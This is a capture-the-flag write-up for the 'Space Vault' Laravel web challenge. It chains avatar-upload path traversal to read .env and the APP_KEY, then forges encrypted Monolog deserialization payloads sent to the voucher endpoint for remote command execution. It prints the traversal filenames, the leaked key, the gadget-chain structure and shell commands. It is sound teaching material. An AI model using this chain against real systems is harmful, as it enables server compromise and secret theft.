# Space Vault Writeup

## Challenge Summary

- Challenge type: Web / Laravel
- Goal: Recover the flag from the remote instance
- Final flag: `gigem{142v31_d3c2yp7_15_d4n9320u5_743f9c}`

## Initial Source Review

The provided archive contains a Laravel application under `src/` plus container files.

The main routes are:

```php
Route::middleware(['auth'])->group(function() {
    Route::get('/', [DashboardController::class, 'index'])->name('dashboard');
    Route::get('/account', [AccountController::class, 'index'])->name('account');
    Route::get('/mining', [MiningController::class, 'index'])->name('mining');
    Route::get('/vouchers', [VouchersController::class, 'index'])->name('vouchers');
    Route::get('/transactions', [TransactionsController::class, 'index'])->name('transactions');
    Route::get('/avatar', [AccountController::class, 'getAvatar']);

    Route::post('/account', [AccountController::class, 'update']);
    Route::post('/account/avatar', [AccountController::class, 'updateAvatar']);
    Route::post('/mining/collect', [MiningController::class, 'collect']);
    Route::post('/transactions', [TransactionsController::class, 'send']);
    Route::post('/vouchers', [VouchersController::class, 'create']);
    Route::post('/vouchers/redeem', [VouchersController::class, 'redeem']);
});
```

Two parts matter immediately:

1. Hidden avatar functionality
2. Voucher decryption

## Vulnerability 1: Arbitrary File Read via Avatar Path Traversal

The interesting code is in `src/app/Http/Controllers/AccountController.php`:

```php
public function updateAvatar(Request $request)
{
    $request->validate([
        'avatar' => 'required|image|max:2048'
    ]);

    /** @var \App\Models\User $user */
    $user = Auth::user();
    
    if ($user->avatar) {
        $previousPath = Storage::disk('public')->path($user->avatar);
        if (file_exists($previousPath))
            unlink($previousPath);
    }

    $name = $_FILES['avatar']['full_path'];
    $path = "/var/www/storage/app/public/avatars/$name";
    $request->file('avatar')->storeAs('avatars', basename($name), 'public');

    $user->avatar = $path;
    $user->save();

    return redirect()->back();
}

public function getAvatar(Request $request)
{
    $path = Auth::user()->avatar;

    if (!$path)
        return response()->json(['error' => 'No avatar set.']);

    return response()->file($path);
}
```

### Why this is vulnerable

`$_FILES['avatar']['full_path']` is client-controlled metadata. The browser or client can submit:

```text
../../../../../../etc/passwd
```

The application then stores:

```text
/var/www/storage/app/public/avatars/../../../../../../etc/passwd
```

Later, `response()->file($path)` resolves and returns that file.

### Important subtlety

The upload itself is still saved using:

```php
storeAs('avatars', basename($name), 'public')
```

So the file write is restricted to the basename, but the path stored in the database is not. That is what turns this into arbitrary file read.

### Hidden route

The UI does not expose an avatar form, but the route exists:

```php
Route::post('/account/avatar', [AccountController::class, 'updateAvatar']);
```

So this is intended to be found by source review or route probing.

## Vulnerability 2: Unsafe `decrypt()` on User Input

In `src/app/Http/Controllers/VouchersController.php`:

```php
public function redeem(Request $request)
{
    $data = $request->validate([
        'voucher' => 'required|string'
    ]);

    try {
        $voucher = decrypt($data['voucher']);
    } catch (DecryptException $e) {
        return back()->withErrors([
            'voucher' => 'Invalid voucher.'
        ]);
    }

    /** @var \App\Models\User $user */
    $user = Auth::user();
    $user->balance += $voucher['amount'];
    $user->save();

    return redirect()->back();
}
```

Laravel's `decrypt()` unserializes the decrypted plaintext. If the attacker knows `APP_KEY`, they can forge arbitrary encrypted serialized data. That can become object injection and then RCE if the target has a useful gadget chain.

## Container Behavior and Flag Placement

`entrypoint.sh` moves the flag to a random filename under `/`:

```sh
mv /tmp/flag.txt /$(openssl rand -hex 12)-flag.txt
```

That means:

- reading `/flag.txt` directly will not work
- arbitrary file read alone is not enough unless we can discover the random name
- we need either directory listing, wildcard-capable command execution, or another primitive

This is why the voucher bug becomes the real finishing primitive.

## Live Instance Verification

Target:

```text
https://be5fc20d-9875-4cba-a432-1a2accdf3a8a.tamuctf.com
```

### Step 1: Register and log in

The app behaved exactly like the provided source. A normal account registration and login gave access to `/account`, `/vouchers`, and the hidden `/avatar` route.

### Step 2: Confirm file read through avatar traversal

I uploaded a valid 1x1 PNG while spoofing the client filename as:

```text
../../../../../../etc/passwd
```

Then I requested:

```text
GET /avatar
```

and received `/etc/passwd`, confirming arbitrary file read.

## Reading Useful Files from the Instance

The first high-value target was `.env`:

```text
../../../../../../var/www/.env
```

The live instance returned:

```env
APP_KEY=base64:A9ZSJU+bC9KqjyAsKtXl4hIOeqKIwT78EtmOO73DGRg=
APP_ENV=production
...
```

This is the critical secret. Once `APP_KEY` is known, attacker-controlled Laravel ciphertext can be forged.

Next, I read:

```text
../../../../../../var/www/vendor/composer/installed.json
```

This showed:

- `laravel/framework` version `v12.55.1`
- `monolog/monolog` version `3.10.0`

Those versions matter because the object injection chain must match the target runtime.

## Why the Voucher Endpoint Is RCE

Laravel encryption format is:

1. Serialize plaintext
2. AES-CBC encrypt it with `APP_KEY`
3. Build JSON:

```json
{"iv":"...","value":"...","mac":"...","tag":""}
```

4. Base64-encode the JSON

On decrypt:

1. Verify MAC
2. Decrypt
3. `unserialize(...)`

So if we know `APP_KEY`, we can build a valid ciphertext whose plaintext is a malicious serialized object graph.

## Choosing the Gadget Chain

The target uses Monolog 3.10.0. PHPGGC includes Monolog 3 gadget chains, including a `GroupHandler -> BufferHandler` chain.

The useful logic is:

- `GroupHandler::__destruct()` comes from parent `Handler::__destruct()`
- that calls `close()`
- `GroupHandler::close()` calls `close()` on nested handlers
- `BufferHandler::close()` calls `flush()`
- `flush()` calls `handleBatch()` on its nested handler
- `GroupHandler::handle()` processes records through `$processors`

By controlling:

- the `buffer` contents
- the `processors` array

we can turn record processing into:

```php
system(end(get_object_vars($record)));
```

where the final extracted value is our shell command.

## Payload Structure

The serialized payload used the Monolog chain embedded in an array so that destruction happens immediately after `decrypt()` returns.

The practical structure was:

```php
[
    "amount" => 0,
    7 => Monolog\Handler\GroupHandler(
        handlers = [
            Monolog\Handler\BufferHandler(
                handler = reference to GroupHandler,
                buffer = [
                    Monolog\LogRecord(
                        level = Monolog\Level::Debug,
                        formatted = "shell command here"
                    )
                ],
                processors = ["get_object_vars", "end", "system"]
            )
        ]
    ),
    7 => 7
]
```

That duplicate integer key is the fast-destruction trick. It causes the object to be destroyed right after unserialization, so the Monolog destructor path executes during voucher redemption.

## First-Stage RCE Test

Before going for the flag, I verified code execution with a harmless command:

```sh
sh -c 'id >/tmp/rce_test'
```

I submitted the forged encrypted voucher to:

```text
POST /vouchers/redeem
```

Then I used the avatar file-read bug to read:

```text
../../../../../../tmp/rce_test
```

The result was:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

That confirmed real server-side command execution.

## Final Flag Recovery

Because the flag filename is randomized under `/`, the cleanest command is wildcard-based:

```sh
sh -c 'cat /*-flag.txt >/tmp/flag_out'
```

This works because the shell expands `/*-flag.txt` to the random file path created by the entrypoint.

After sending a second forged voucher with that command, I read:

```text
../../../../../../tmp/flag_out
```

and received:

```text
gigem{142v31_d3c2yp7_15_d4n9320u5_743f9c}
```

## End-to-End Exploit Flow

1. Register and log in.
2. Use `POST /account/avatar` with a valid image and traversal filename.
3. Read `/var/www/.env` through `GET /avatar`.
4. Extract `APP_KEY`.
5. Read `/var/www/vendor/composer/installed.json` to identify compatible gadget versions.
6. Forge a Laravel-encrypted serialized Monolog payload.
7. Send it to `POST /vouchers/redeem`.
8. Use the command:

```sh
sh -c 'cat /*-flag.txt >/tmp/flag_out'
```

9. Read `/tmp/flag_out` back through the avatar file-read bug.
10. Recover the flag.

## Why This Challenge Is Solved by Chaining Bugs

Either bug alone is not enough to finish cleanly:

- Avatar traversal gives arbitrary file read, but the flag name is randomized.
- Voucher decryption gives unsafe deserialization, but only if `APP_KEY` is known.

Together they form a full chain:

```text
avatar LFI/path traversal -> read .env -> obtain APP_KEY -> forge encrypted object -> voucher decrypt unserialize -> RCE -> wildcard-read random flag path
```

That is the intended exploitation path.

## Reproduction Notes

### Traversal upload shape

The uploaded content must still pass Laravel's `image` validation, so use a real PNG or JPEG. Only the filename metadata needs to be malicious.

Example traversal filename:

```text
../../../../../../var/www/.env
```

### Encryption notes

Laravel encrypts serialized plaintext by default. The voucher endpoint uses `decrypt($payload)` with the default `unserialize=true`, so the plaintext must be a valid serialized PHP value.

The live key was:

```text
base64:A9ZSJU+bC9KqjyAsKtXl4hIOeqKIwT78EtmOO73DGRg=
```

which decodes to a 32-byte AES-256-CBC key.

## Security Issues Present in Source

Besides the main exploit chain, the source also contains:

### Plaintext password update bug

`AccountController::update()` writes a new password without hashing it:

```php
if ($credentials['password'])
    $user->password = $credentials['password'];
```

Registration hashes passwords correctly, but account update does not.

### Voucher replay logic bug

Created vouchers are never marked as spent. So any valid voucher can be redeemed repeatedly for infinite balance.

That bug is not needed for the solve, but it is still a real application flaw.

## Final Answer

```text
gigem{142v31_d3c2yp7_15_d4n9320u5_743f9c}
```
